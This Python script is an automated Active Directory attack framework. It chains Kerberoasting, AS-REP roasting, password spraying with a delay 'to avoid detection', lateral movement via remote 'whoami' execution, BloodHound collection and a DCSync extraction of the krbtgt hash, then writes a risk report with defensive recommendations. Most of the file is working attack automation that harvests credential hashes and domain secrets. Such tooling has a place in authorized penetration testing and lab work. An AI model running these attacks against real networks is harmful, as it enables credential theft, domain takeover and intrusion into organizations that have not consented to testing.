#!/usr/bin/env python3
"""
Automated Active Directory Attack Framework
Author: AD Security Lab Team
Description: Comprehensive framework for testing AD security controls
"""

import subprocess
import argparse
import time
import json
import sys
import os
from datetime import datetime
from typing import Dict, List, Optional

class ADAttackFramework:
    def __init__(self, domain: str, dc_ip: str, username: str, password: str):
        self.domain = domain
        self.dc_ip = dc_ip
        self.username = username
        self.password = password
        self.results = {}
        self.start_time = datetime.now()
        
    def log_result(self, attack_type: str, success: bool, details: str = ""):
        """Log attack results"""
        self.results[attack_type] = {
            'success': success,
            'timestamp': datetime.now().isoformat(),
            'details': details
        }
        
        status = "SUCCESS" if success else "FAILED"
        print(f"[{datetime.now().strftime('%H:%M:%S')}] {attack_type}: {status}")
        if details:
            print(f"    Details: {details}")

    def kerberoasting_attack(self) -> bool:
        """Execute Kerberoasting attack"""
        print("\n[+] Starting Kerberoasting Attack...")
        
        try:
            # Discover service accounts
            cmd = f"GetUserSPNs.py {self.domain}/{self.username}:{self.password} -dc-ip {self.dc_ip}"
            result = subprocess.run(cmd.split(), capture_output=True, text=True, timeout=30)
            
            if "No entries found" in result.stdout:
                self.log_result("Kerberoasting", False, "No service accounts found")
                return False
                
            # Request service tickets
            cmd = f"GetUserSPNs.py {self.domain}/{self.username}:{self.password} -dc-ip {self.dc_ip} -request -outputfile kerberoast_{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt"
            result = subprocess.run(cmd.split(), capture_output=True, text=True, timeout=60)
            
            if result.returncode == 0:
                # Count number of hashes obtained
                hash_count = result.stdout.count('$krb5tgs$')
                self.log_result("Kerberoasting", True, f"Obtained {hash_count} service ticket hashes")
                return True
            else:
                self.log_result("Kerberoasting", False, result.stderr)
                return False
                
        except subprocess.TimeoutExpired:
            self.log_result("Kerberoasting", False, "Timeout expired")
            return False
        except Exception as e:
            self.log_result("Kerberoasting", False, str(e))
            return False

    def asreproasting_attack(self) -> bool:
        """Execute AS-REP Roasting attack"""
        print("\n[+] Starting AS-REP Roasting Attack...")
        
        try:
            cmd = f"GetNPUsers.py {self.domain}/{self.username}:{self.password} -dc-ip {self.dc_ip} -request -outputfile asrep_{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt"
            result = subprocess.run(cmd.split(), capture_output=True, text=True, timeout=60)
            
            if "$krb5asrep$" in result.stdout:
                hash_count = result.stdout.count('$krb5asrep$')
                self.log_result("ASREPRoasting", True, f"Obtained {hash_count} AS-REP hashes")
                return True
            else:
                self.log_result("ASREPRoasting", False, "No AS-REP roastable accounts found")
                return False
                
        except subprocess.TimeoutExpired:
            self.log_result("ASREPRoasting", False, "Timeout expired")
            return False
        except Exception as e:
            self.log_result("ASREPRoasting", False, str(e))
            return False

    def password_spraying_attack(self, userlist: str, password_list: List[str]) -> bool:
        """Execute password spraying attack"""
        print("\n[+] Starting Password Spraying Attack...")
        
        try:
            success_count = 0
            for password in password_list:
                print(f"    Trying password: {password}")
                
                cmd = f"crackmapexec smb {self.dc_ip} -u {userlist} -p {password} --continue-on-success"
                result = subprocess.run(cmd.split(), capture_output=True, text=True, timeout=120)
                
                if "[+]" in result.stdout:
                    success_count += result.stdout.count("[+]")
                
                # Add delay to avoid detection
                time.sleep(5)
            
            if success_count > 0:
                self.log_result("PasswordSpraying", True, f"Found {success_count} valid credentials")
                return True
            else:
                self.log_result("PasswordSpraying", False, "No valid credentials found")
                return False
                
        except subprocess.TimeoutExpired:
            self.log_result("PasswordSpraying", False, "Timeout expired")
            return False
        except Exception as e:
            self.log_result("PasswordSpraying", False, str(e))
            return False

    def enumerate_domain(self) -> bool:
        """Enumerate domain information"""
        print("\n[+] Starting Domain Enumeration...")
        
        try:
            # Enumerate users
            cmd = f"GetADUsers.py -all {self.domain}/{self.username}:{self.password} -dc-ip {self.dc_ip}"
            result = subprocess.run(cmd.split(), capture_output=True, text=True, timeout=60)
            
            if result.returncode == 0:
                user_count = len([line for line in result.stdout.split('\n') if line.strip() and not line.startswith('[')])
                self.log_result("DomainEnumeration", True, f"Enumerated {user_count} domain users")
                
                # Save enumeration results
                with open(f"domain_enum_{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt", 'w') as f:
                    f.write(result.stdout)
                
                return True
            else:
                self.log_result("DomainEnumeration", False, result.stderr)
                return False
                
        except subprocess.TimeoutExpired:
            self.log_result("DomainEnumeration", False, "Timeout expired")
            return False
        except Exception as e:
            self.log_result("DomainEnumeration", False, str(e))
            return False

    def lateral_movement_test(self, target_hosts: List[str]) -> bool:
        """Test lateral movement capabilities"""
        print("\n[+] Testing Lateral Movement...")
        
        try:
            success_count = 0
            for host in target_hosts:
                cmd = f"crackmapexec smb {host} -u {self.username} -p {self.password} -x whoami"
                result = subprocess.run(cmd.split(), capture_output=True, text=True, timeout=30)
                
                if "Pwn3d!" in result.stdout:
                    success_count += 1
                    print(f"    Successfully accessed: {host}")
                
            if success_count > 0:
                self.log_result("LateralMovement", True, f"Accessed {success_count}/{len(target_hosts)} hosts")
                return True
            else:
                self.log_result("LateralMovement", False, "No hosts accessible")
                return False
                
        except subprocess.TimeoutExpired:
            self.log_result("LateralMovement", False, "Timeout expired")
            return False
        except Exception as e:
            self.log_result("LateralMovement", False, str(e))
            return False

    def bloodhound_collection(self) -> bool:
        """Execute BloodHound data collection"""
        print("\n[+] Starting BloodHound Data Collection...")
        
        try:
            cmd = f"bloodhound-python -d {self.domain} -u {self.username} -p {self.password} -ns {self.dc_ip} -c all"
            result = subprocess.run(cmd.split(), capture_output=True, text=True, timeout=300)
            
            if result.returncode == 0:
                # Count generated files
                json_files = [f for f in os.listdir('.') if f.endswith('.json') and 'bloodhound' in f.lower()]
                self.log_result("BloodHoundCollection", True, f"Generated {len(json_files)} data files")
                return True
            else:
                self.log_result("BloodHoundCollection", False, result.stderr)
                return False
                
        except subprocess.TimeoutExpired:
            self.log_result("BloodHoundCollection", False, "Timeout expired")
            return False
        except Exception as e:
            self.log_result("BloodHoundCollection", False, str(e))
            return False

    def dcsync_test(self) -> bool:
        """Test DCSync capabilities (requires high privileges)"""
        print("\n[+] Testing DCSync Capabilities...")
        
        try:
            cmd = f"secretsdump.py {self.domain}/{self.username}:{self.password}@{self.dc_ip} -just-dc-user krbtgt"
            result = subprocess.run(cmd.split(), capture_output=True, text=True, timeout=60)
            
            if "krbtgt:" in result.stdout and "aes256-cts-hmac-sha1-96" in result.stdout:
                self.log_result("DCSync", True, "Successfully extracted krbtgt hash")
                return True
            else:
                self.log_result("DCSync", False, "Insufficient privileges or error occurred")
                return False
                
        except subprocess.TimeoutExpired:
            self.log_result("DCSync", False, "Timeout expired")
            return False
        except Exception as e:
            self.log_result("DCSync", False, str(e))
            return False

    def generate_report(self):
        """Generate comprehensive attack report"""
        report = {
            'assessment_info': {
                'domain': self.domain,
                'dc_ip': self.dc_ip,
                'username': self.username,
                'start_time': self.start_time.isoformat(),
                'end_time': datetime.now().isoformat(),
                'duration': str(datetime.now() - self.start_time)
            },
            'attack_results': self.results,
            'summary': {
                'total_attacks': len(self.results),
                'successful_attacks': sum(1 for r in self.results.values() if r['success']),
                'failed_attacks': sum(1 for r in self.results.values() if not r['success'])
            }
        }
        
        # Calculate risk score
        successful_critical = sum(1 for attack, result in self.results.items() 
                                if result['success'] and attack in ['DCSync', 'Kerberoasting'])
        total_successful = report['summary']['successful_attacks']
        
        if successful_critical > 0:
            risk_level = "CRITICAL"
        elif total_successful > 3:
            risk_level = "HIGH"
        elif total_successful > 1:
            risk_level = "MEDIUM"
        else:
            risk_level = "LOW"
        
        report['risk_assessment'] = {
            'level': risk_level,
            'score': (total_successful / len(self.results)) * 100,
            'recommendations': self.get_recommendations()
        }
        
        # Save report
        filename = f"ad_attack_report_{self.domain}_{datetime.now().strftime('%Y%m%d_%H%M%S')}.json"
        with open(filename, 'w') as f:
            json.dump(report, f, indent=2)
        
        print(f"\n[+] Assessment completed! Risk Level: {risk_level}")
        print(f"[+] Report saved to: {filename}")
        
        return report

    def get_recommendations(self) -> List[str]:
        """Generate security recommendations based on results"""
        recommendations = []
        
        if self.results.get('Kerberoasting', {}).get('success'):
            recommendations.append("Implement strong passwords for service accounts or use Group Managed Service Accounts (gMSA)")
            recommendations.append("Monitor for unusual TGS requests (Event ID 4769)")
        
        if self.results.get('ASREPRoasting', {}).get('success'):
            recommendations.append("Enable Kerberos pre-authentication for all user accounts")
            recommendations.append("Regularly audit accounts with pre-auth disabled")
        
        if self.results.get('PasswordSpraying', {}).get('success'):
            recommendations.append("Implement account lockout policies and monitor for authentication failures")
            recommendations.append("Deploy multi-factor authentication (MFA)")
        
        if self.results.get('DCSync', {}).get('success'):
            recommendations.append("Audit and restrict replication permissions")
            recommendations.append("Monitor for DCSync activities (Event ID 4662)")
            recommendations.append("Implement privileged access management (PAM)")
        
        if self.results.get('LateralMovement', {}).get('success'):
            recommendations.append("Implement network segmentation and micro-segmentation")
            recommendations.append("Deploy endpoint detection and response (EDR) solutions")
        
        # General recommendations
        recommendations.extend([
            "Enable advanced audit logging and SIEM monitoring",
            "Regularly update and patch all domain controllers and servers",
            "Implement Just-in-Time (JIT) access for administrative accounts",
            "Conduct regular security awareness training for users"
        ])
        
        return recommendations

def main():
    parser = argparse.ArgumentParser(description="Automated AD Attack Framework")
    parser.add_argument('-d', '--domain', required=True, help='Target domain')
    parser.add_argument('-dc', '--dc-ip', required=True, help='Domain controller IP')
    parser.add_argument('-u', '--username', required=True, help='Username for authentication')
    parser.add_argument('-p', '--password', required=True, help='Password for authentication')
    parser.add_argument('--userlist', help='User list file for password spraying')
    parser.add_argument('--passwords', nargs='+', default=['Password123!', 'Welcome123', 'Company123!'], 
                       help='Passwords for spraying attack')
    parser.add_argument('--targets', nargs='+', help='Target hosts for lateral movement')
    parser.add_argument('--attacks', nargs='+', 
                       choices=['enum', 'kerberoast', 'asrep', 'spray', 'lateral', 'bloodhound', 'dcsync'],
                       default=['enum', 'kerberoast', 'asrep', 'bloodhound'],
                       help='Attacks to execute')
    
    args = parser.parse_args()
    
    print("=" * 60)
    print("Active Directory Security Assessment Framework")
    print("=" * 60)
    print(f"Target Domain: {args.domain}")
    print(f"Domain Controller: {args.dc_ip}")
    print(f"Username: {args.username}")
    print(f"Selected Attacks: {', '.join(args.attacks)}")
    print("=" * 60)
    
    # Initialize framework
    framework = ADAttackFramework(args.domain, args.dc_ip, args.username, args.password)
    
    # Execute selected attacks
    if 'enum' in args.attacks:
        framework.enumerate_domain()
    
    if 'kerberoast' in args.attacks:
        framework.kerberoasting_attack()
    
    if 'asrep' in args.attacks:
        framework.asreproasting_attack()
    
    if 'spray' in args.attacks and args.userlist:
        framework.password_spraying_attack(args.userlist, args.passwords)
    
    if 'lateral' in args.attacks and args.targets:
        framework.lateral_movement_test(args.targets)
    
    if 'bloodhound' in args.attacks:
        framework.bloodhound_collection()
    
    if 'dcsync' in args.attacks:
        framework.dcsync_test()
    
    # Generate final report
    framework.generate_report()

if __name__ == "__main__":
    main()
